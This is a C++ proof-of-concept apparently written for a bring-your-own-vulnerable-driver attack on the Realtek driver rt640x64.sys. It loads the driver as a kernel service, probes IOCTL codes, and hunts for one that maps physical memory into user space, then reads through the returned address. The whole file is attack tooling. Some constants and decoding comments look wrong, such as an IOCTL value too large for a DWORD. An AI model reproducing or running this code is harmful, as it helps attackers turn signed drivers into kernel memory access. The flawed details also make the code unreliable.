// p6_ioctl_poc.cpp — P6: IOCTL discovery PoC for rt640x64.sys (Realtek NIC).
//
// USAGE (on VM with snapshot):
//   cl /EHsc p6_ioctl_poc.cpp /link advapi32.lib
//   p6_ioctl_poc.exe <path\to\rt640x64.sys>
//
// What it does:
//   1. Loads rt640x64.sys as a SCM service (needs SYSTEM or admin).
//   2. Opens \\.\\RealTekCard (or Global\\RealTekVirtualDevice as fallback).
//   3. For each IOCTL, probes with a 128-byte zeroed input buffer and reads
//      up to 128 bytes of output.  Marks successful DeviceIoControl calls and
//      inspects the output for kernel / user-mode VA patterns.
//   4. Specifically tries MmMapIoSpace-style input (phys_addr + size) on each
//      IOCTL to discover which code triggers the physical memory mapping.
//
// VM / Safety:
//   Run ONLY on a disposable VM with a snapshot taken beforehand.
//   Restore snapshot on BSOD before retrying.
//   Never run on bare metal.

#include <windows.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <vector>
#include <cstring>

// ----------------------------------------------------------------
// Known IOCTL codes from P3 static analysis
// ----------------------------------------------------------------
static const DWORD IOCTLS[] = {
    0x00003567e0,  // DevType=0x35, Func=0x9f8, Method=BUFFERED
    0x00fefee6,    // DevType=0xfe, Func=0xfb9, Method=OUT_DIRECT
    0x05f5e100,    // DevType=0x5f5, Func=0x840, Method=BUFFERED
    0x4b787541,    // DevType=0x4b78, Func=0xd50, Method=DIRECT
    0x80000000,    // DevType=0x8000, Func=0x000, Method=BUFFERED
    0x80000002,    // DevType=0x8000, Func=0x000, Method=OUT_DIRECT
    0x80000005,    // DevType=0x8000, Func=0x001, Method=DIRECT
    0x8000001a,    // DevType=0x8000, Func=0x006, Method=OUT_DIRECT
    0x80010001,    // DevType=0x8001, Func=0x000, Method=DIRECT
    0x81688169,    // DevType=0x8168 (RTL8168), Func=0x05a, Method=DIRECT
    0x9502f900,    // DevType=0x9502, Func=0xe40, Method=BUFFERED
};

// ----------------------------------------------------------------
// Physical addresses to probe (well-known safe reads)
// ----------------------------------------------------------------
struct PhysProbe { uint64_t phys; uint64_t size; const char* label; };
static const PhysProbe PHYS_PROBES[] = {
    { 0x0000000000001000ULL, 0x1000, "lowmem_page1" },
    { 0x00000000000A0000ULL, 0x1000, "VGA_bios" },
    { 0x00000000000F0000ULL, 0x1000, "system_bios" },
};

static HANDLE g_device = INVALID_HANDLE_VALUE;
static std::wstring g_svc_name = L"byovd_rtk";

// ----------------------------------------------------------------
static bool load_driver(const wchar_t* path) {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) { std::wcerr << L"OpenSCManager: " << GetLastError() << L"\n"; return false; }

    // Delete stale service if present
    SC_HANDLE svc = OpenServiceW(scm, g_svc_name.c_str(), SERVICE_ALL_ACCESS);
    if (svc) {
        SERVICE_STATUS ss{};
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }

    svc = CreateServiceW(scm, g_svc_name.c_str(), g_svc_name.c_str(),
                         SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER,
                         SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
                         path, nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!svc) {
        std::wcerr << L"CreateService: " << GetLastError() << L"\n";
        CloseServiceHandle(scm);
        return false;
    }

    if (!StartServiceW(svc, 0, nullptr)) {
        DWORD err = GetLastError();
        if (err != ERROR_SERVICE_ALREADY_RUNNING) {
            std::wcerr << L"StartService: " << err << L"\n";
            DeleteService(svc);
            CloseServiceHandle(svc); CloseServiceHandle(scm);
            return false;
        }
    }

    CloseServiceHandle(svc); CloseServiceHandle(scm);
    std::wcout << L"[+] Driver loaded\n";
    return true;
}

static bool open_device() {
    static const wchar_t* names[] = {
        L"\\\\.\\RealTekCard",
        L"\\\\.\\Global\\RealTekVirtualDevice",
        L"\\\\.\\RealTekVirtualDevice",
    };
    for (auto n : names) {
        g_device = CreateFileW(n, GENERIC_READ | GENERIC_WRITE,
                               FILE_SHARE_READ | FILE_SHARE_WRITE,
                               nullptr, OPEN_EXISTING, 0, nullptr);
        if (g_device != INVALID_HANDLE_VALUE) {
            std::wcout << L"[+] Opened device " << n << L"\n";
            return true;
        }
        std::wcout << L"[-] " << n << L" failed: " << GetLastError() << L"\n";
    }
    return false;
}

static void unload_driver() {
    if (g_device != INVALID_HANDLE_VALUE) { CloseHandle(g_device); g_device = INVALID_HANDLE_VALUE; }
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, g_svc_name.c_str(), SERVICE_ALL_ACCESS);
    if (svc) {
        SERVICE_STATUS ss{};
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

static void hex_dump(const uint8_t* p, size_t n) {
    for (size_t i = 0; i < n && i < 32; ++i)
        std::cout << std::setw(2) << std::setfill('0') << std::hex << (int)p[i] << ' ';
    if (n > 32) std::cout << "...";
    std::cout << std::dec << "\n";
}

static bool looks_like_va(uint64_t v) {
    return (v > 0xFFFF000000000000ULL) || (v > 0x00007F0000000000ULL && v < 0x0000800000000000ULL);
}

// ----------------------------------------------------------------
int wmain(int argc, wchar_t* argv[]) {
    if (argc < 2) {
        std::wcerr << L"Usage: p6_ioctl_poc.exe <path\\rt640x64.sys>\n";
        return 1;
    }

    if (!load_driver(argv[1])) return 2;
    Sleep(500);
    if (!open_device()) {
        unload_driver();
        return 3;
    }

    uint8_t in_buf[128]{};
    uint8_t out_buf[128]{};

    std::cout << "\n=== Phase 1: Blind probe (zeroed input) ===\n";
    for (auto ioctl : IOCTLS) {
        std::memset(out_buf, 0, sizeof(out_buf));
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(g_device, ioctl,
                                  in_buf, sizeof(in_buf),
                                  out_buf, sizeof(out_buf),
                                  &ret, nullptr);
        std::cout << "  IOCTL 0x" << std::hex << std::setw(8) << std::setfill('0') << ioctl
                  << (ok ? " OK" : " FAIL") << " ret=" << std::dec << ret
                  << " err=" << GetLastError() << "  out: ";
        if (ok && ret >= 8) {
            uint64_t v{}; std::memcpy(&v, out_buf, 8);
            if (looks_like_va(v)) std::cout << "[VA!] 0x" << std::hex << v << " ";
        }
        hex_dump(out_buf, ret);
    }

    std::cout << "\n=== Phase 2: MmMapIoSpace probe ===\n";
    for (auto& probe : PHYS_PROBES) {
        for (auto ioctl : IOCTLS) {
            // Layout A: { phys_lo, phys_hi, size }  (12-byte)
            uint32_t lo = (uint32_t)(probe.phys & 0xFFFFFFFF);
            uint32_t hi = (uint32_t)(probe.phys >> 32);
            uint64_t sz = probe.size;
            std::memset(in_buf, 0, sizeof(in_buf));
            std::memcpy(in_buf,     &lo, 4);
            std::memcpy(in_buf + 4, &hi, 4);
            std::memcpy(in_buf + 8, &sz, 8);

            std::memset(out_buf, 0, sizeof(out_buf));
            DWORD ret = 0;
            BOOL ok = DeviceIoControl(g_device, ioctl,
                                      in_buf, 16,
                                      out_buf, sizeof(out_buf),
                                      &ret, nullptr);
            if (!ok) continue;
            uint64_t v{};
            if (ret >= 8) std::memcpy(&v, out_buf, 8);
            if (v > 0 && !looks_like_va(v) && v < 0xFFFF000000000000ULL) {
                // Possibly a user-mode mapping in a weird range — print it
            }
            if (v > 0) {
                std::cout << "  [MAP HIT] ioctl=0x" << std::hex << ioctl
                          << " phys=" << probe.label << " -> va=0x" << v << "\n";
                // Try to read first 8 bytes from the mapped VA
                volatile uint64_t read_val = *reinterpret_cast<volatile uint64_t*>(v);
                std::cout << "    read @ va: 0x" << read_val << "\n";
            }
        }
    }

    std::cout << "\n=== Phase 3: Realtek-specific probes (RTL8168 IOCTL family) ===\n";
    // RTL8168 diagnostic: typically takes a register offset + value
    // Try IOCTL 0x81688169 with various structures
    struct RtkReg32 { uint32_t offset; uint32_t value; };
    struct RtkPhys  { uint64_t phys; uint32_t size; uint32_t flags; };

    // Sub-probe: register read
    for (uint32_t off = 0; off < 0x100; off += 0x10) {
        RtkReg32 rq{ off, 0 };
        DWORD ret = 0; uint32_t out32 = 0;
        if (DeviceIoControl(g_device, 0x81688169, &rq, sizeof(rq), &out32, sizeof(out32), &ret, nullptr) && ret == 4) {
            std::cout << "  RTK reg[0x" << std::hex << off << "] = 0x" << out32 << "\n";
        }
    }

    unload_driver();
    std::cout << "\n[*] Done. Check above for MAP HIT or VA! markers.\n";
    return 0;
}
